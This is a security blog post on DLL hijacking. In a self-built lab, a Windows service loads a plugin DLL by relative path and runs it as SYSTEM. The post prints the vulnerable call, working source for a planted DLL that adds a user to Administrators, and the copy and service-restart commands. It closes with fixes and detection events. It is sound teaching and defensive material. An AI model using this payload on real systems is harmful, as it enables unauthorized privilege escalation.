---
layout: post
title: "DLL hijacking: when a relative LoadLibrary call runs as SYSTEM"
date: 2026-03-13
description: A missing path in one LoadLibraryA call turns a Windows service into local privilege escalation.
categories: [windows-security]
tags: [windows-internals, privilege-escalation]
---

A Windows service that loads a DLL by name instead of by full path leaves the
choice of file to the loader. If a standard user can write to a directory the
loader checks first, the service loads that user's DLL instead of the intended
one. Services usually run as `NT AUTHORITY\SYSTEM`, so the result is a local
privilege escalation that needs no exploit, only a file copy.

I set this up in a lab, as a service called `EuroSky_InventorySync`, to see how
little it takes. The answer is one missing path.

## The DLL search order

When a program calls `LoadLibraryA("helper.dll")` and passes only a file name,
Windows has to decide which `helper.dll` it means. It walks a fixed list of
directories. The order varies with system settings, but it normally starts
like this:

1. The directory the application was loaded from.
2. The system directory, `C:\Windows\System32`.
3. The 16-bit system directory.
4. The Windows directory, `C:\Windows`.
5. The current working directory.
6. The directories in the `PATH` environment variable.

The first match wins. So a DLL with the right name, in a directory searched
earlier than the real one, gets loaded instead.

## The flawed code

The service initializes a plugin like this:

```c
// Loads a DLL without specifying a full path.
void InitializeSyncPlugin() {

    const char* pluginPath = "inventory_helper_ext.dll";
    HINSTANCE hPlugin = LoadLibraryA(pluginPath); // <-- the bug

    if (hPlugin != NULL) {
        StartSyncFunc pInitPlugin = (StartSyncFunc) GetProcAddress(hPlugin, "StartSync");
        if (pInitPlugin != NULL) {
            pInitPlugin();
        } else {
            OutputDebugString(_T("EuroSky_InventorySync: StartSync function not found in DLL."));
        }
        FreeLibrary(hPlugin);
    }
    // ... error handling omitted
}
```

`LoadLibraryA("inventory_helper_ext.dll")` is the whole problem. The path is
relative, so the search order decides. The service runs as SYSTEM, which means
whatever that search turns up runs as SYSTEM too.

## What an attacker needs

Two conditions, both required:

1. The service loads a DLL by relative path, as above.
2. The attacker can write to a directory that comes early in the search order.
   In practice that is the service's own install directory.

The second condition is the one that usually fails on a properly installed
product. On this lab machine it was true because I configured the ACL on
`C:\Program Files\EuroSky\bin\` that way — a misconfiguration I introduced
myself to study the rest of the chain. Finding that condition on a real host is
the hard part of this technique, not the DLL.

## The DLL I planted

The service looks for an exported function named `StartSync`, so the DLL has to
export one. Instead of syncing inventory, it adds the local user `bob` to the
Administrators group:

```cpp
#include <windows.h>
#include <lm.h>
#pragma comment(lib, "netapi32.lib")

void FileSync() {
    LPCWSTR targetUser = L"bob";
    PCWSTR targetGroup = L"Administrators";
    LOCALGROUP_MEMBERS_INFO_3 memberInfo = {0};
    memberInfo.lgrmi3_domainandname = (LPWSTR)targetUser;

    NET_API_STATUS status = NetLocalGroupAddMembers(NULL, targetGroup, 3,
                                                    (LPBYTE)&memberInfo, 1);
}

extern "C" __declspec(dllexport) void StartSync() {
    FileSync();
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    return TRUE;
}
```

Planting it is a copy:

```dos
copy C:\Users\bob\Desktop\inventory_helper_ext.dll "C:\Program Files\EuroSky\bin\"
```

## Triggering it

The DLL loads when the service starts, so the service has to be restarted:

```dos
net stop EuroSky_InventorySync
net start EuroSky_InventorySync
```

That command is the weak point of the chain. Stopping and starting a service
normally requires administrator rights, which is what the attacker does not
have yet. In a real intrusion you would wait for a reboot, or for the service
to crash and restart on its own. On my lab machine I restarted it by hand,
which means this run does not prove the trigger is reachable from a standard
user account.

Once the service does start, it searches its own `bin` directory first, finds
`inventory_helper_ext.dll`, loads it as SYSTEM and calls `StartSync()`. The
user `bob` is now a local administrator.

## How to break the chain

### Use absolute paths

This is the fix at the code level:

```c
// vulnerable
HINSTANCE hPlugin = LoadLibraryA("inventory_helper_ext.dll");

// fixed
HINSTANCE hPlugin = LoadLibraryA("C:\\Program Files\\EuroSky\\bin\\plugins\\inventory_helper_ext.dll");
```

### Restrict directory permissions

If a standard user cannot write into the install directory, condition 2 fails
and the rest does not matter. Auditing write access on directories under
`C:\Program Files\` catches this class of bug without touching any source code.

### Constrain the search order

`SetDefaultDllDirectories` limits where the loader may look, and
`LoadLibraryEx` with flags such as `LOAD_LIBRARY_SEARCH_APPLICATION_DIR`
narrows it per call.

## What a defender would see

The useful signals are on the file system and the group membership, not the
load itself:

- A DLL appearing in a service's install directory, written by a non-admin
  account. Sysmon Event ID 11 (file create) on `C:\Program Files\` covers it.
- Sysmon Event ID 7 (image load) showing a service process loading a module
  that is unsigned or outside its expected set.
- Security Event ID 4732, a member added to a local group. `bob` joining
  Administrators is the payload's only lasting effect, and it is logged by
  default.

I did not test any of this against a commercial EDR product, so I can say what
the technique does and what gets logged, but nothing about what a given product
would block.

This was done on an isolated lab machine I built, with a service I wrote. The
permissions that made it work were ones I set.
